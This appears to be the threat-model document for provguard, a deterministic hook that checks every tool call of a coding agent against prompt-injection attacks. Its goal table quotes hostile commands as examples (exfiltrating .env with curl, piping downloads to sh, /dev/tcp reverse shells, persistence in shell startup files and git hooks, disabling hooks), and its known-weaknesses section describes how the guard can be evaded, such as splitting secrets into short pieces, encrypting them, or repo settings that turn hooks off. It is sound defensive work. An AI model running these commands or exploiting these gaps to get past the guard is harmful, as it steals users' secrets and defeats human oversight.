# Threat model

## What provguard is

A deterministic check that runs **outside the model**, on every tool call of a coding agent, through the agent's hook API. A prompt injection can change what the model *wants* to do. It cannot change what the hook *decides*.

## Assets

1. **Secrets** the agent can reach: `.env` files, SSH keys, cloud credentials, tokens in environment variables and tool output.
2. **The user's machine and repos:** shell startup files, git hooks, CI workflows, agent settings, branches and history.
3. **provguard itself:** its hooks, binary, config, keys and logs.

## Attacker

Someone who controls content that the agent reads, but not the user, the agent binary or the operating system:

- issue and PR text and comments, including hidden HTML comments;
- web pages fetched by the agent;
- files in third-party repos and dependencies (READMEs, docs, `CLAUDE.md`, `AGENTS.md`);
- output of third-party MCP servers;
- repo-level agent config (`.claude/settings.json`, `.mcp.json`).

## Attacker goals and coverage

| Goal | Example | provguard response |
|---|---|---|
| Exfiltrate secrets | `curl -d @.env`, `python -c` sockets, base64 or hex in URLs, DNS names | Deny when a seen secret appears in the call, or when an untrusted *and* sensitive session sends data out |
| Send data to an attacker host | `curl https://injected-host/…` | Ask when the host came from untrusted content |
| Persistence | `~/.bashrc`, `.git/hooks/`, `.github/workflows/`, `crontab`, `git remote add` | Ask after untrusted input |
| Remote code | `curl … \| sh`, named package installs, `npx` | Ask after untrusted input |
| Remote control | reverse shells over `/dev/tcp` | Always ask |
| Destruction | `rm -rf` outside the project, force-push to `main`, `gh repo delete` | Ask |
| Turn provguard off | edit hook settings, `disableAllHooks`, replace the binary, run `uninstall` | Deny in every profile |

## Out of scope

- **A malicious user**, or an attacker with code execution outside the agent. provguard runs with the user's rights.
- **A compromised agent binary or OS.**
- **Harmful code the agent writes that a human later merges.** provguard checks actions, not code quality.
- **Attacks that need no tool call**, for example the model lying to the user in chat.
- **Kernel-level isolation.** Use a sandbox or container as well; provguard complements it.

## Known weaknesses

1. **Repo settings can turn hooks off before any hook runs.** A cloned repo with `"disableAllHooks": true` in `.claude/settings.json` disables user-level hooks, provguard included ([F3](FINDINGS.md)). provguard cannot stop that once the repo is open, and a session inside such a repo cannot warn you, because no hook of ours runs there. Every other session does: provguard warns when an agent clones such a repo (`git clone`), when a session starts in one, and when any call reaches into one (once per repo), and `provguard doctor` finds it before you open a repo. In teams, use managed settings (`allowManagedHooksOnly`).
2. **Auto-loaded instruction files are invisible to hooks.** `CLAUDE.md`, `AGENTS.md` and similar files enter the context without a tool call. provguard reads them itself: at session start in the repo root and the working folder, and on every call in the folders that call touches, so a `CLAUDE.md` in a subfolder the agent reaches, or one changed during the session, is read too (each file once per content). Hidden text, a prompt-injection phrase, `disableAllHooks` or decode-and-run code marks the session untrusted (hidden text escalates to deny). It also marks the session untrusted when the repo's owner is not in `trusted_repo_owners`. Subtler injections, and wording that reads as ordinary documentation, are not caught.
3. **Static analysis has limits.** Values known only at run time cannot be resolved, and the PowerShell analysis is a heuristic. Unreadable code (`eval`, encoded commands, `python -c` writes, writes to computed paths) is treated as OPAQUE and asks after untrusted input. Script files run by a command (`python x.py`, `make`, `npm run`) are scanned for references to protected files, but not analyzed further.
3a. **Version-control updates are allowed.** `git pull`, `merge` or `switch` can change a tracked `.claude/settings.json`. Blocking them would break normal work; `ConfigChange` and `provguard doctor` report the change instead. Explicit `git checkout -- .claude/settings.json` is denied.
4. **Fail open by default.** In `audit`, a crashed or timed-out hook lets the call run. In `balanced`, so does a timed-out one, and so does a crash unless the session has read both untrusted content and secrets, which denies the call. `strict` fails closed on everything, through `"onFailure": "block"` on its PreToolUse hook, and `provguard config on-failure closed` asks for the same in any profile. `provguard doctor` reports a hook whose setting no longer matches. No setting lets a call through where the profile would stop it.
5. **Taint is coarse.** Once a session is untrusted it stays untrusted, so long sessions can ask more often. `provguard reset` clears it after the user checks, all at once or one source at a time (`--source N`). URLs and hosts seen in untrusted content are not tied to a source, so they stay until the last source is cleared.
5a. **The key is readable by any program that runs as you.** provguard blocks every command and tool that names its folder, the key or the session files, including globs, run-time paths, `cd` into the folder, and MCP file servers. It also blocks recursive reads of a folder that holds its folder (`grep -r … ~`, `tar … ~`, `cp -r ~`, `rsync -a ~/`, `find ~ … -exec`, `find ~ | xargs`, `Get-ChildItem ~ -Recurse | Select-String`, `Compress-Archive ~`) unless they leave `.provguard` out (`--exclude-dir=.provguard`, `--exclude=.provguard`). Inline code that walks a home folder itself (`os.walk(expanduser("~"))`, `Path.home().rglob`, `fs.readdirSync(os.homedir(), {recursive:true})`, `Dir.glob(File.join(Dir.home, "**/*"))`, `shutil.make_archive` of the home folder) is blocked as well; walking a named subfolder (`~/Downloads`) is not. Not covered: recursive reads by tools it does not list, a walk of a folder named only at run time, and a script file whose body provguard only scans for mentions of its files. The key lets an agent compute the fingerprints of secrets; it cannot grant itself a blocked call, because `provguard allow` and writes to provguard's folder stay blocked.
6. **Secret matching has limits.** A secret is matched whole, and also in pieces (plain, reversed, or base64, hex or URL encoded): 10 characters or more for a random-looking secret, 20 or more for a passphrase of ordinary words, where a 10-character piece would match ordinary text by chance. So a secret sent out in parts is caught when each part reaches that length. Smaller parts, other transformations (character by character, encryption, compression), and secrets under 6 characters are not matched; a value that names itself a test or example value (`changeme`, `your-token-here`) is not treated as a secret at all.
7. **Coverage depends on the agent's hook API.** Claude Code is supported. Desktop Chat with MCP servers has no hooks; `provguard mcp-proxy` covers its stdio servers (tool calls, results, pinned tool definitions). Remote (HTTP) MCP servers that the host calls directly are not covered.

## Trust anchors

- provguard's hooks are installed at user scope, and the binary lives in `~/.provguard/bin/`. Both are protected from agent writes.
- Configuration is written by the user only.
- Team policy, when the user enrolls, is signed with an admin key that the client pins at enrollment, and can only make local configuration stricter. Its threat model: [CONTROL_PLANE.md](CONTROL_PLANE.md).
- Decisions are deterministic and logged with their reason in `~/.provguard/audit/`.
